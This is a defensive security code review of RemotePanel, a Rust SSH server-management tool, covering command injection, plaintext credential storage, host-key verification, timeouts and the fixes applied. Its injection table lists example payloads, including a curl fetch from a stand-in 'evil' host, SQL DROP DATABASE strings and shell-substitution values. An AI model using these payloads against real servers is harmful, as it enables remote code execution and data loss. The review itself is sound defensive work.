# RemotePanel — Architecture & Code Review

**Scope:** all workspace source (7,561 lines of Rust across `crates/core`, `crates/cli`, `crates/gui`).
**Method:** full source read, `cargo check --workspace --all-targets`, `cargo clippy --workspace --all-targets`, `cargo test --workspace`, plus targeted probes for file permissions and shell expansion.
**Baseline:** compiles cleanly, clippy is clean, 8/8 tests pass at review time.
**Current verification:** 44 unit tests + an in-process SSH integration test, `cargo clippy --workspace --all-targets -- -D warnings`, and a release build all pass.

**Bottom line (at review time):** the structure is clean and the Rust is idiomatic, but the remote-execution layer was not safe to point at production servers. The single most important issue was that `CommandBuilder::wrap` left `$` and backticks unescaped, so the outer login shell expanded them before `sudo` ever ran. That one flaw both enabled command injection and broke legitimate commands (MongoDB was non-functional because of it). Credentials were also stored in plaintext in a world-readable SQLite file, host keys were not verified, key-only hosts could not use `sudo`, and there were no timeouts.

## Fixes applied in the hardening pass

The following review items have been implemented in this workspace:

- **Command transport:** `wrap` now single-quotes the whole inner script; `read_file`/`write_file`/`list_dir` quote paths; remote writes stream the payload into a mode-`0600` temp file owned by the SSH user and then `sudo` moves it into place, so contents no longer appear in the remote command line; base64 decode errors on an empty block. Regression tests cover payload quoting, atomic writes, and empty blocks.
- **Input validation/quoting:** added strict validators (`is_safe_token`, `is_safe_domain`, `is_email`, `is_ip`, `is_cidr`, `is_safe_schedule`, `is_safe_component`, regex/sed escaping) and applied them to vhost names, php.ini values/versions, MySQL charset/passwords, PostgreSQL passwords, certbot email/domains, Pure-FTPd homes, cron users/schedules, backup names/destinations, alias targets, script paths, Roundcube webroot, and cert lineage names.
- **Secrets:** the data directory is `0700` and the DB/export files `0600` (with regression tests); exports are written atomically; `Host` and `Destination` have redacted `Debug`; `server show` redacts `sudo_password` and secret-looking settings keys.
- **SSH:** TOFU host-key pinning in a `known_hosts` file next to the DB (`GOPANEL_STRICT_HOST_KEYS=1` for strict mode); RSA hash negotiation; connect/authentication/command timeouts, keepalives, always-EOF, and an 8 MiB output cap; `sudo_password` with a `sudo -n` probe; SSH-agent auth (`SSH_AUTH_SOCK`), keyboard-interactive fallback with `GOPANEL_OTP`, and a minimal `~/.ssh/config` importer for `HostName`/`User`/`Port`/`IdentityFile`. A KEX mismatch automatically falls back to the system OpenSSH client (`GOPANEL_SSH_TRANSPORT=auto|russh|openssh`) with a separate `known_hosts.openssh` and a mode-0600 askpass secret. An in-process russh test server exercises host-key pinning, password auth, exec, exit status, EOF/close, and the fallback's password/exec path.
- **Audit/config history:** commands are logged to SQLite with redaction; vhost/php.ini writes snapshot the previous content to `config_backups`; vhost writes run `apachectl configtest`/`nginx -t` and roll back on failure.
- **Temp files/atomicity:** unique `mktemp`-style paths, `umask 077`, cleanup, mode `0600` for cron/hosts/resolv/netrc files; backups are mode `0600`; deployed scripts default to `/usr/local/sbin`.
- **Service correctness:** crontab read-modify-write preserves comments/blank lines/`MAILTO`; nginx handles `sites-available` and `conf.d`; Apache supports Debian and RHEL layouts; PHP supports Debian and Remi layouts/service names; Postfix mailbox passwords are hashed into a Dovecot passwd-file (path configurable via `GOPANEL_DOVECOT_USERS`); scheduled FTP/S3 backups use the real `$ARCHIVE` name; s3cmd gets credentials; SSL parses SANs/days remaining, uses `--expand`, and supports revocation; CSF/UFW/firewalld are auto-detected; IP/CIDR and regex validation are typed/escaped; Docker uses `--`.
- **Service lifecycle:** every service row now has Install/Uninstall actions plus bulk Install/Uninstall with confirmations; uninstall removes packages through apt/dnf/yum while preserving configuration and database data, and refreshes service/web-server detection.
- **Database grants:** MySQL, PostgreSQL, and MongoDB pages can create a database and a user/role with read, read/write, or all privileges across one or many selected databases; database lists populate checkboxes and support comma-separated manual names.
- **Manage Site:** local `sites` registry (per host) with a site list, remote file browser, upload/download, safe file deletion, SSL reconfiguration (self-signed/Let's Encrypt), and full site deletion (vhost, Node service, certificates, optional document root). Files are read/written via base64-safe SSH helpers.
- **Site Wizard:** five-stage domain/directory/type/SSL/review flow that provisions an Apache or nginx vhost, creates the document root, scaffolds static/PHP/Node files, runs `npm install` for Node, creates a systemd service with a reverse proxy, generates either a self-signed certificate (OpenSSL, 365 days) or a Let's Encrypt certificate through certbot's Apache/nginx plugin (email + public DNS required), and reports the exact result. Existing index/Node files are preserved.
- **Live firewall console:** full-width page-scrollable layout with selectable connection rows and a complete selected-socket panel (protocol, addresses, process/PID, queues, firewall state), selected-peer block/unblock, two-second snapshot of CSF/UFW/firewalld state, live `ss` connections, `/proc/net/dev` traffic totals, derived RX/TX rates and a rolling chart, per-connection block (deny rule + `ss -K`/conntrack termination), unblock/remove rule actions, filtering, loopback toggle, and backend/rule-count cards.
- **Installed-service pages:** the Services catalog enforces Apache/nginx exclusivity and PHP prerequisites; installed phpMyAdmin, Redis, Node.js, Composer, and WP-CLI appear as tabs and in an Installed Services sidebar group. phpMyAdmin gets a connection/integration page; nginx publishing uses a dedicated port 8081 to avoid vhost conflicts. Service credentials are stored in a local `service_credentials` table; phpMyAdmin can generate/reset a dedicated MySQL admin login, and database-user forms save the username/password after the remote operation succeeds for later reveal/copy.
- **Design system:** dark and light palettes with elevated cards, consistent borders/status colors, improved muted-text contrast, and a collapsible icon-only navigation rail (`⌘B` / `Ctrl+B`) alongside the full sidebar.
- **Connection gate:** startup now lands on a full-window server list with per-server Connect actions, edit/delete, and Add & Connect; SSH authentication and OS detection run before the workspace opens. A top-bar Log out action clears the active server and returns to the list.
- **Web server routing:** live Apache/nginx detection (installed + running), a unified Web Server page that renders the active server, start/stop/restart controls, a package-removal switch path, mutually exclusive Services checkboxes, and Configuration tabs that hide the server that is not installed. `SystemInfo`/Dashboard shows the active web server.
- **Configuration hub:** tabbed MySQL/Apache/nginx/PHP/Modules/Fail2Ban/System screen with settings cards, toggle switches, validated writes, `configtest`/rollback for Apache and nginx, PHP `php.ini` editing and module toggles, Fail2Ban `jail.local` + runtime jail control, hostname changes, and a system-updates table. `SystemInfo` now carries OS/IP/load/memory/disk/CPU metrics for the dashboard gauges.
- **GUI design system:** custom dark/light theme with a coherent palette, typography, spacing, rounded cards, status pills, hand-drawn line icons, branded sidebar, page headers, empty states, command palette, and modal server/confirmation dialogs. The dashboard now loads OS/IP/load/memory/disk/CPU data automatically and renders disk/memory/CPU gauges plus a service summary; the server form is a scrollable modal with “Add & Connect”.
- **CLI/GUI:** `--sudo-password`, `--key-password`, `--password-stdin`, `--ssh-config`, `--auth agent`; duplicate server-name detection; transactional import; OS arch from `uname -m`; GUI sudo-password field, SSH-agent choice, SSH-config import, host-change result clearing, correct service restart units, real timestamps, certificate days-left/revoke, secure import/export, confirmation modals for the main destructive actions (including vhost overwrite), local backup list/prune/restore, generic package install, and the Scripts screen no longer requires a host. Added a **Services** screen matching the original panel's dashboard catalog: status detection, checkboxes, per-service Settings links, and “Install Selected Services” for Apache, MySQL, PHP, certbot, fail2ban, Composer, NodeJS, WP-CLI, phpMyAdmin, and Redis.
- **Integrity:** catalog scripts can carry an optional SHA-256; WP-CLI is verified against its published SHA-512; Roundcube can be pinned with `GOPANEL_ROUNDCUBE_SHA256`.
- **Repo:** README, MIT LICENSE, `.gitignore`, CI workflow, `rust-version = "1.88"`, resolver 3, `#![deny(unsafe_code)]`, and a macOS bundle script that builds first.

Still open (not blocking the main security fixes):

- `ProxyJump` and the full `~/.ssh/config` surface (`Include`, `Match`, `CanonicalizeHostname`); the current importer covers host/user/port/identity.
- Deep per-stack configuration after service installation (vhosts, database users, PHP-FPM pools) is still manual on the corresponding screens; DNS-zone management is not implemented.
- `russh` does not implement `sntrup761x25519-sha512@openssh.com` natively; the app now falls back to the system OpenSSH client for these servers (separate `known_hosts.openssh` and a mode-0600 askpass secret). A server-side `KexAlgorithms` change remains the cleanest fix.
- S3 keys and the scheduled FTP password still appear in a root-only script/`argv`; a separate `0600` credential file would be stricter.
- Signature verification for catalog scripts is not implemented; only optional SHA-256 pinning.
- A few settings writes (e.g. php.ini) still do not prompt; the main drop/delete/remove/purge/upgrade/vhost-overwrite actions are confirmed.
- The nested `crates/*/.git` directories and large `target` trees were left in place (they are now git-ignored).

---

## Second review pass (2026-10-27)

Fixes applied on top of the hardening pass. **These changes were made without
access to crates.io, so they have only been syntax-checked (`rustfmt`) and the
pure helpers unit-tested standalone — run `cargo clippy --workspace --all-targets
-- -D warnings` and `cargo test --workspace` before shipping.** A backup of the
previous sources is in `review-fixes-backup-2026-10-26.tar.gz`.

Functional bugs:

- PHP sites no longer require npm (`chown_directory` ran `npm install`).
- A site whose SSL step fails is still reported as created (with a warning), so it is saved and can be managed / have SSL retried.
- Apache removal uses per-distro package lists (`apache2` vs `httpd`); apt no longer aborts on the missing name.
- UFW denies are inserted at position 1 so earlier allow rules cannot shadow them.
- `hosts::remove` removes only the matching name; other names on the line (e.g. `localhost`) are kept.
- phpMyAdmin is configured for the detected web server instead of always Apache.
- `detect_os` separates `uname -m` and `uname -s` (arch was `"x86_64\nLinux"`).
- Cron user listing uses sudo (the Debian spool is root-only).
- The insecure-catalog override accepts `REMOTEPANEL_ALLOW_INSECURE_SCRIPTS` (as the error message says) as well as `GOPANEL_…`.

Security:

- New `SshSession::sudo_with_input[_as]` stages stdin in a 0600 temp file; secrets are no longer interpolated into sudo command lines (which sudo logs to auth.log and `ps` exposes). Used for MySQL/PostgreSQL SQL, MongoDB `createUser`, Pure-FTPd passwords, Dovecot password hashing (`openssl passwd -6 -stdin`), and S3 credentials.
- Scheduled FTP/S3 backups read credentials from `/etc/remotepanel/backup-<name>.{netrc,env}` (0600) instead of embedding them in the script.
- Audit redaction covers every occurrence (PostgreSQL passwords appeared twice) and MongoDB `pwd:`.
- Hostnames/usernames starting with `-` are rejected, and the OpenSSH fallback passes `--` before the destination (option injection → local command execution).
- Manage Site file operations verify with `realpath` on the server that paths stay inside the site directory (symlink escapes).
- Deleting a site's files requires a directory below a web root (`/var/www/<x>`, `/srv/<x>`, `/opt/<x>`, `/home/<user>/<x>`).
- Catalog scripts must be explicitly `approved`, and are installed root-owned.
- Commands ending with `exit-signal` (or no status) are failures, not exit 0.
- Backup archives use `mktemp` instead of a predictable `/tmp` path.
- Firewall deny / live block / fail2ban ban refuse the operator's own `SSH_CONNECTION` address.

Reliability and performance:

- `sudo -S -p ''` keeps the password prompt out of error messages.
- Timeouts cover sending stdin; the OpenSSH fallback writes stdin concurrently with reading output.
- `restorecon` after installing files (SELinux labels from `/tmp`).
- Config rollbacks use `read_existing`, which distinguishes "missing" from "unreadable", so a failed read can no longer delete a vhost or blank `jail.local`.
- Site Wizard / site deletion use a graceful Apache reload instead of a full restart, and only reload after a passing config test.
- GNU tar exit code 1 (file changed while read) no longer fails backups.
- SQLite: `busy_timeout` set before schema work, WAL mode, and pruning on open (logs: 90 days / 100k rows; 20 config snapshots per file).
- New `PollSession`: the dashboard (5 s) and firewall console (2 s) reuse one session instead of logging in on every refresh, with audit logging disabled for polling.

Not done in this pass (need new dependencies or a compiler to do safely): OS keychain storage for credentials, passphrase-encrypted exports, streaming output for long commands, a shared session pool for all GUI actions, splitting `app.rs`/`configuration.rs`, database dumps / retention / FTPS for backups, using stored DB admin credentials, and making the in-memory store fallback blocking.

## 1. What RemotePanel does

RemotePanel is a **local-first reimplementation of the original control-panel feature set's server-control feature set**. It is not a web panel installed on the server: it is an SSH orchestration client that runs on your Mac (or any desktop) and manages remote Linux hosts.

```
┌──────────────────────┐        ┌──────────────────────┐
│ CLI (clap)           │        │ GUI (egui)           │
│ ~30 subcommands      │        │ 23 screens + bus     │
└──────────┬───────────┘        └──────────┬───────────┘
           │                               │
           └──────────────┬────────────────┘
                          ▼
                 ┌──────────────────┐
                 │  core            │
                 │                  │
                 │  Store (SQLite)  │  hosts, logs, config_backups
                 │  SshSession      │  russh + sudo -S
                 │  service::*      │  per-service command builders
                 │  export          │  .remotepanel JSON, remotepanel.conf
                 │  scripts         │  reqwest catalog client
                 └────────┬─────────┘
                          │ SSH (password or PEM key)
                          ▼
                 managed Linux host
                 (Apache, Nginx, PHP, MySQL, …)
```

### Feature map

| Area | Implemented |
|---|---|
| Server inventory | Add/edit/delete/test servers; hostname, port, user; password, PEM key, or SSH-agent auth; `~/.ssh/config` import; OS detection |
| Web | Apache/nginx vhost list, read, write, enable/disable, restart; nginx `-t` |
| Data | MySQL/MariaDB databases + users + grants; PostgreSQL databases + roles + grants; MongoDB list/drop |
| Runtime | PHP versions, php.ini get/set, FPM pools/restart |
| Mail/files | Postfix domains, mailboxes, aliases, reload; Pure-FTPd accounts |
| Security | CSF/UFW/firewalld allow/deny; Fail2ban jails/status/ban/unban; certbot issue/renew/revoke/list |
| Platform | Docker container lifecycle; Varnish status/backends/purge/restart; `/etc/hosts`; resolv.conf nameservers |
| Automation | tar backups to local/FTP/S3, one-shot/cron, local list/prune; community scripts with optional SHA-256; phpMyAdmin/Roundcube/WP-CLI + generic package installers |
| System | Info snapshot, pending updates, upgrade, reboot-required |
| App | SQLite store, import/export `.remotepanel`, command logs UI, remotepanel.conf preview, theme toggle |

### Security model (as implemented)

- SSH host keys were accepted unconditionally at review time ([ssh.rs:14-18](crates/core/src/ssh.rs:14-18)); see the fixes section for the current TOFU code.
- Password auth uses the stored SSH password; key auth decodes the stored PEM.
- Privileged commands are sent as `sudo -S /bin/bash -c "…"` with the **SSH password** written to stdin ([ssh.rs:126-139](crates/core/src/ssh.rs:126-139)).
- All state, including passwords and private keys, lives in a local SQLite database.

That model is reasonable for a personal admin tool, but each of those bullets has a concrete problem covered below.

---

## 2. Executive summary

| Severity | Count | Themes |
|---|---|---|
| **P0 — fix before production use** | 7 | command injection, plaintext world-readable secrets, no host-key verification, no sudo password for key auth, hangs/timeouts, unsafe temp files, missing input validation |
| **P1 — correctness/security bugs** | ~15 | error swallowing, dead audit log, crontab data loss, nginx/Apache layout mismatch, postfix password ignored, broken MongoDB, stale GUI results, cert details |
| **P2 — design/UX/packaging** | ~20 | session reuse, migrations, confirmations, feature gaps, README/LICENSE/CI, repo hygiene |

The code shows good instincts — centralized validation helpers, parameterized SQL, base64 file transport, an `Error` enum, a GUI message bus, and a healthy set of unit tests — but the command transport undermines the helpers at the last step.

---

## 3. P0 — critical findings

### P0-1. `CommandBuilder::wrap` lets the outer shell expand `$` and backticks

**Where:** [exec.rs:69-77](crates/core/src/exec.rs:69-77)

```rust
let escaped = inner.replace('\\', "\\\\").replace('"', "\\\"");
format!("sudo -S /bin/bash -c \"{escaped}\"")
```

The remote login shell parses the generated command. Everything inside the double quotes is still subject to **parameter expansion, command substitution, and backtick expansion** before `/bin/bash -c` starts. Only `\` and `"` are escaped.

**Proof:** replicating the function and replacing `sudo -S` with a harmless printer:

```
built: printf ... /bin/bash -c "echo '$(id)'"
<echo 'uid=1000(user) ...'>
```

The `$(id)` ran in the outer shell even though it was inside inner single quotes. This means [`sh_single_quote`](crates/core/src/service/mod.rs:49) does **not** protect a value once it passes through `wrap`.

**Consequences**

- Any user-controlled value containing `$(...)` or backticks executes as the SSH user before `sudo` (root if the SSH user is root).
- Values containing `"` break the inner command because `wrap` unescapes them for the inner `bash -c`.
- Legitimate shell variables are expanded too early. **MongoDB is currently broken** because of this: `SHELL_PICK` sets `S=mongosh`, then the command uses `$S`, but the outer shell expands `$S` to empty before `bash -c` runs ([mongodb.rs:7-13](crates/core/src/service/mongodb.rs:7-13), [mongodb.rs:27](crates/core/src/service/mongodb.rs:27), [mongodb.rs:45](crates/core/src/service/mongodb.rs:45)). Result: `bash -c "…; --quiet --eval …"` → `--quiet: command not found`.

**Fix (minimal):** single-quote the whole inner script, which suppresses expansion until the inner shell parses it:

```rust
fn sh_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

pub fn wrap(&self, inner: &str) -> String {
    if !self.sudo {
        return inner.to_string();
    }
    let script = sh_quote(inner);
    match &self.run_as {
        Some(u) => format!("sudo -S -u {} /bin/bash -c {script}", sh_quote(u)),
        None => format!("sudo -S /bin/bash -c {script}"),
    }
}
```

`sudo -S` still reads the password from stdin; `bash -c` does not read stdin, so the existing password-then-EOF flow continues to work. Add tests that build a payload such as `echo '$(id)'` and assert the generated command is **not** expanded when run through `sh -c` with `sudo` replaced by a capture command.

**Fix (better):** avoid a second shell entirely. Use `sudo -n`/`sudo -S` with `bash -s` and stream the script on stdin after the password line, or execute a small helper over SFTP. Whichever transport is chosen, keep a single well-tested quoting layer.

**Also fix:** [`read_file`](crates/core/src/exec.rs:81), [`write_file`](crates/core/src/exec.rs:88), and [`list_dir`](crates/core/src/exec.rs:95) interpolate `path` with no quoting at all. Even after `wrap` is fixed, a path with a space or `;` is wrong. Quote with `sh_quote(path)`.

---

### P0-2. Multiple call sites interpolate user input without validation

These are independent of P0-1 and remain exploitable even if the transport is hardened. The payloads are values a normal user can type into the CLI or GUI.

| Location | Value | Example payload | Impact |
|---|---|---|---|
| [apache.rs:39](crates/core/src/service/apache.rs:39), [apache.rs:46](crates/core/src/service/apache.rs:46), [apache.rs:57](crates/core/src/service/apache.rs:57), [apache.rs:67](crates/core/src/service/apache.rs:67) | vhost `name` | `$(curl -s https://evil/x)` | RCE as SSH user |
| [nginx.rs:25](crates/core/src/service/nginx.rs:25), [nginx.rs:31](crates/core/src/service/nginx.rs:31), [nginx.rs:41](crates/core/src/service/nginx.rs:41), [nginx.rs:49](crates/core/src/service/nginx.rs:49) | site `name` | same | RCE |
| [php.rs:52-57](crates/core/src/service/php.rs:52-57) | php.ini `value` | `x' ; id ; '` | breaks out of `sed` single quotes |
| [php.rs:66](crates/core/src/service/php.rs:66), [php.rs:81](crates/core/src/service/php.rs:81) | PHP `version` | `8.1; id` | RCE |
| [mysql.rs:22](crates/core/src/service/mysql.rs:22) | `charset` | `utf8mb4; DROP DATABASE x; --` | SQL injection as MySQL root |
| [mysql.rs:48](crates/core/src/service/mysql.rs:48) | user `password` | `x'; DROP DATABASE x; --` or `x"; id; "` | SQL/shell injection |
| [postgresql.rs:65](crates/core/src/service/postgresql.rs:65) | role `password` | `x$(id)` / `` x`id` `` | shell injection (the SQL `'` is correctly doubled, but `$`/backticks are not escaped) |
| [postfix.rs:81-85](crates/core/src/service/postfix.rs:81) | alias `to` | `$(id)` | RCE (single-quoted, but the outer shell still expands `$`) |
| [backup.rs:80-104](crates/core/src/service/backup.rs:80) | FTP/S3 host, user, password, dir, bucket, keys, region | `$(id)` | RCE / malformed URLs (single-quoted, but `$` expands in the outer shell) |
| [ssl.rs:55](crates/core/src/service/ssl.rs:55) | `email` | `a@b.com; id` or `$(id)` | RCE |
| [pureftpd.rs:34](crates/core/src/service/pureftpd.rs:34) | `home` | `/var/www;id;` or `$(id)` | RCE |
| [crontab.rs:16](crates/core/src/service/crontab.rs:16), [crontab.rs:32](crates/core/src/service/crontab.rs:32) | `user` | `root; id` | RCE as root |
| [backup.rs:113](crates/core/src/service/backup.rs:113) + [backup.rs:43-58](crates/core/src/service/backup.rs:43-58) | backup `name` | `a/b` or `/../../etc/x` | unvalidated name is concatenated into the `/tmp` archive path; a helper dir/symlink under `/tmp` lets the root `tar -f` write outside the intended directory |
| [scripts.rs:262](crates/core/src/service/scripts.rs:262), [scripts.rs:267](crates/core/src/service/scripts.rs:267) | deploy `path` with spaces | `/tmp/my script.sh` | wrong file/invocation |
| [installers.rs:45-46](crates/core/src/service/installers.rs:45-46) | Roundcube `webroot` with spaces | `/var/www/my site` | broken `mkdir`/`tar`/`chown` |

**Fix:** add and use narrow validators at the entry point of each service function:

```rust
pub fn is_filename(s: &str) -> bool { is_safe_token(s) }          // vhost names
pub fn is_charset(s: &str) -> bool { is_safe_token(s) }           // utf8mb4
pub fn is_path_component(s: &str) -> bool { ... }                 // filenames
pub fn is_cron_schedule(s: &str) -> bool { /* 5 fields, no \n */ }
pub fn is_email(s: &str) -> bool { /* strict, no shell chars */ }
```

Then quote what remains with `sh_quote`/`sh_single_quote`, and never rely on validation alone.

**Specific hardening**
- `php::set_ini`: build the `sed` script as a single-quoted shell word (`sh_quote(&format!("s|...|...|"))`) and escape `'`; also escape regex metacharacters in `key` (PHP keys contain `.`).
- `mysql::create_user` / `postgresql::create_role`: feed SQL through stdin (`mysql` reads from stdin; `psql -f -`) and keep the password out of `argv` and out of `ps`.
- `pureftpd`: quote `home`, validate it with `is_safe_path`, and add `--` before the username.
- `crontab`: validate `user`, split/validate the schedule, and see P1-3 for preserving the file.
- `backup::run`: validate `name` with `is_safe_token` before building `archive_name`.
- `scripts::deploy` and `installers`: reject spaces in paths or quote every use.

---

### P0-3. Credentials are stored in plaintext and world-readable

**Where:** [store.rs:53-60](crates/core/src/store.rs:53-60), [export.rs:13-18](crates/core/src/export.rs:13-18)

Probe on this machine:

```
drwxr-xr-x  /tmp/dsh-remotepanel-test
-rw-r--r--  /tmp/dsh-remotepanel-test/remotepanel.sqlite
-rw-r--r--  /tmp/dsh-remotepanel-test/out.remotepanel
```

Both files contain SSH passwords and private keys. On a multi-user Mac, any local user can read every managed server's credentials. The GUI claims “credentials never leave this machine” ([servers.rs:16](crates/gui/src/ui/servers.rs:16)) and “Data never leaves this machine except over SSH” ([meta.rs:155](crates/gui/src/ui/meta.rs:155)) — true for the network, misleading for local confidentiality.

**Fix**
- Create the data directory with `0700` and the database with `0600` ([`Store::open`](crates/core/src/store.rs:53)).
- Write `.remotepanel` exports with `0600` using `OpenOptionsExt::mode`.
- On macOS, prefer Keychain / Security.framework; on Linux, Secret Service; or encrypt the secrets with a key derived from a user passphrase (`age`/`ring`).
- Implement redacted `Debug` for `Host` and `Destination` ([model.rs:7](crates/core/src/model.rs:7), [backup.rs:11](crates/core/src/service/backup.rs:11)) so accidental `{:?}` cannot leak secrets.
- Redact `settings` in `server show` ([main.rs:1413-1425](crates/cli/src/main.rs:1413-1425)) — currently only `password`, `private_key`, and `key_password` are masked.

---

### P0-4. Host keys are not verified

**Where:** [ssh.rs:14-18](crates/core/src/ssh.rs:14-18)

```rust
async fn check_server_key(&mut self, _: &PublicKeyOrCertificate) -> Result<bool, Self::Error> {
    Ok(true)
}
```

Combined with sending the login password to `sudo` over the same channel, a MITM can impersonate a host, capture the SSH password, and then capture the sudo password. This is the highest-risk pairing in the codebase.

**Fix**
- Store a host-key fingerprint (or use `~/.ssh/known_hosts`) and compare on every connect.
- On first connect, show a TOFU dialog/CLI prompt with the fingerprint; on mismatch, refuse and require an explicit override.
- Consider `russh::keys::check_known_hosts` if the version exposes it; otherwise implement the comparison against a stored fingerprint.

---

### P0-5. Key-authenticated hosts cannot run privileged commands

**Where:** [ssh.rs:126-139](crates/core/src/ssh.rs:126-139), [main.rs:756-760](crates/cli/src/main.rs:756-760), [inputs.rs:108-120](crates/gui/src/inputs.rs:108-120)

`SshSession::sudo` always feeds `self.host.password` to `sudo -S`. For key auth:

- CLI `server add --auth key` leaves `password` empty.
- GUI `to_host` explicitly does `host.password.clear()` when key auth is selected.

So `sudo -S` receives `"\n"`, fails (or retries), and every service operation on a key-only host is broken. This is both a functional bug and a security design smell: the SSH login password is silently reused as the sudo password.

**Fix**
- Add `sudo_password: Option<String>` to `Host` (and a `--sudo-password` prompt in CLI, a field in GUI).
- Try `sudo -n true` first; only feed a password if that fails.
- If no sudo password is configured, report a clear error: “sudo requires a password; set one for this host or configure NOPASSWD.”
- Do not require the SSH password for key auth.

---

### P0-6. No connect/command timeouts; stdin is not always closed

**Where:** [ssh.rs:31-52](crates/core/src/ssh.rs:31-52), [ssh.rs:77-123](crates/core/src/ssh.rs:77-123)

`client::Config::default()` leaves `inactivity_timeout` and `keepalive_interval` as `None` (verified in the vendored `russh` 0.64.1 source). `connect` and the `channel.wait()` loop are not wrapped in `tokio::time::timeout`. A dead host, a firewall black hole, or a command that waits for stdin hangs the task forever.

Additionally, when `stdin` is `None`, the code never calls `channel.eof()` ([ssh.rs:93-102](crates/core/src/ssh.rs:93-102)). Commands that read stdin (a deployed script, `cat` with no args, an interactive tool) will block until the server times out — if it ever does.

**Fix**

```rust
const CONNECT_TIMEOUT: Duration = Duration::from_secs(20);
const COMMAND_TIMEOUT: Duration = Duration::from_secs(120);

let config = Arc::new(client::Config {
    inactivity_timeout: Some(Duration::from_secs(60)),
    keepalive_interval: Some(Duration::from_secs(30)),
    ..Default::default()
});
let mut handle = tokio::time::timeout(
    CONNECT_TIMEOUT,
    client::connect(config, addr, ClientHandler),
).await.map_err(|_| Error::Ssh("connect timed out".into()))??;

// always close stdin
channel.eof().await?;

let out = tokio::time::timeout(COMMAND_TIMEOUT, async {
    // existing read loop
}).await.map_err(|_| Error::Ssh("command timed out".into()))??;
```

Also cap stdout/stderr (for example 8 MiB) or stream them; a `cat /dev/urandom` currently grows memory without bound. Wire a cancel button in the GUI.

---

### P0-7. Predictable temp files in `/tmp` + no atomic writes

Several root-privileged operations use fixed `/tmp` paths or world-readable archives:

| Location | Path | Problem |
|---|---|---|
| [crontab.rs:12](crates/core/src/service/crontab.rs:12) | `/tmp/remotepanel_cron` | symlink attack; stays behind (0644) if `crontab` fails, exposing job content |
| [forwarders.rs:42](crates/core/src/service/forwarders.rs:42) | `/tmp/remotepanel-resolv` | symlink attack; `cat >` non-atomic |
| [hosts.rs:43](crates/core/src/service/hosts.rs:43) | `/tmp/remotepanel-hosts` | same |
| [backup.rs:58](crates/core/src/service/backup.rs:58) | `/tmp/remotepanel-backup-<name>` | predictable name, archive created 0644 (world-readable) and may contain sensitive data; `name` can traverse |
| GUI default [inputs.rs:353](crates/gui/src/inputs.rs:353) | `/tmp/script.sh` | deploying and running a root script from a world-writable directory |

**Fix**
- Use `mktemp` (`/tmp/remotepanel.XXXXXXXX`) with `umask 077` and `chmod 600`; clean up with `trap 'rm -f ...' EXIT`.
- For backups, `umask 077` before `tar`, or `chmod 600` immediately.
- Write config files atomically: decode to a temp file in the same directory, fsync, then `mv` over the target. Take a backup first and validate (`nginx -t` / `apachectl configtest`) before replacing.
- Default deployed scripts to `/usr/local/sbin/` or a root-owned directory, not `/tmp`.

---

## 4. P1 — correctness and security bugs

### P1-1. The audit log is dead code

`Store::insert_log` ([store.rs:151](crates/core/src/store.rs:151)) and `insert_config_backup` ([store.rs:203](crates/core/src/store.rs:203)) have **no callers** anywhere in the workspace. As a result:

- The CLI `logs` command and the GUI Logs screen always show “No log entries.”
- The `LogEntry.cache` field is unused.
- Config backups are never taken, even though the model, schema, and read APIs exist.

**Fix:** introduce a small audit sink in core (for example `Arc<dyn AuditLog>` on `SshSession`, or a callback passed to `exec`) and record every command with host key, timestamp, exit code, truncated response, and a **redacted** command. Wire the sink to SQLite in both CLI and GUI. Add retention (keep N days / N rows) and an index on `logs(server_key, date)`.

### P1-2. Errors are swallowed or blank

- [mysql.rs:61](crates/core/src/service/mysql.rs:61) runs `mysql -e "…" 2>&1` and `expect_ok` reports only `stderr` — which is now empty. Every MySQL failure produces `remote command failed (exit 1): ` with no reason.
- [mongodb.rs:45](crates/core/src/service/mongodb.rs:45) has the same `2>&1` + `expect_ok` pattern.
- [nginx.rs:55-58](crates/core/src/service/nginx.rs:55-58) runs `nginx -t 2>&1` but returns `Ok(stdout)` even when the exit code is non-zero. The UI shows “failure” text as success.
- [apache.rs:39-41](crates/core/src/service/apache.rs:39) and `read_vhost` generally: `decode_base64_block` returns `Ok("")` when the file is missing or unreadable, because the blocks are empty and `base64 -d ""` succeeds. A missing vhost looks like an empty config, and “Save” then creates it.
- [apache.rs:54-71](crates/core/src/service/apache.rs:54) and [nginx.rs:39-52](crates/core/src/service/nginx.rs:39) ignore the exit code of `ln -sf`/`rm -f` and return `Ok(())`, so the UI reports “Enabled” even when it failed.
- Many list functions use `exec` with `2>/dev/null` and ignore the exit code ([apache.rs:26](crates/core/src/service/apache.rs:26), [nginx.rs:12](crates/core/src/service/nginx.rs:12), [firewall.rs:47](crates/core/src/service/firewall.rs:47), [postfix.rs:13](crates/core/src/service/postfix.rs:13), [crontab.rs:16](crates/core/src/service/crontab.rs:16)). Permission errors and missing tools are indistinguishable from “no data.”

**Fix:** never use `2>&1` when you intend to inspect `stderr`; add `stdout` to `Error::Command` (or make `expect_ok` fall back to `stdout` when `stderr` is empty). Check exit codes in every mutating function. For `read_file`, check `out.ok()` and treat zero blocks as `NotFound`. Distinguish “unavailable” from “empty” in list functions.

### P1-2b. `write_file` is double-wrapped (nested `sudo`)

[`CommandBuilder::write_file`](crates/core/src/exec.rs:88) already returns a **fully wrapped** command:

```rust
let decoded = format!("echo '{b64}' | base64 -d > {path}");
self.wrap(&decoded)
```

But every caller then passes it to `SshSession::sudo`, which wraps it **again** ([apache.rs:46-47](crates/core/src/service/apache.rs:46), [nginx.rs:31-32](crates/core/src/service/nginx.rs:31), [crontab.rs:30-31](crates/core/src/service/crontab.rs:30), [backup.rs:138-139](crates/core/src/service/backup.rs:138), [scripts.rs:259-260](crates/core/src/service/scripts.rs:259)). The generated command becomes:

```
sudo -S /bin/bash -c "sudo -S /bin/bash -c \"echo '…' | base64 -d > /path\""
```

This happens to work on some hosts because root's `sudo` is often passwordless, but it is fragile: the inner `sudo` may prompt/fail, it adds a second shell parsing layer, and it defeats the “one quoting layer” goal. It also means the API contract is inconsistent (`read_file` returns a raw command, `write_file` returns a wrapped one).

**Fix:** make `write_file` return the raw inner command (like `read_file`) and let the caller wrap once, or add `write_file_wrapped` and stop calling `sudo` on it. While here, quote `path`, stream the payload instead of putting base64 in `argv`, and write to a temp file + `mv`.

### P1-3. Crontab read-modify-write destroys comments and environment lines

[crontab.rs:14-25](crates/core/src/service/crontab.rs:14) `list` trims and drops blank lines and comments. `add` and `remove_matching` then call `install`, which rewrites the entire crontab from that filtered list ([crontab.rs:28-51](crates/core/src/service/crontab.rs:28)). Every `cron add` silently deletes `# comments`, `MAILTO=`, `PATH=`, and formatting. `remove_matching` rewrites even when nothing matched.

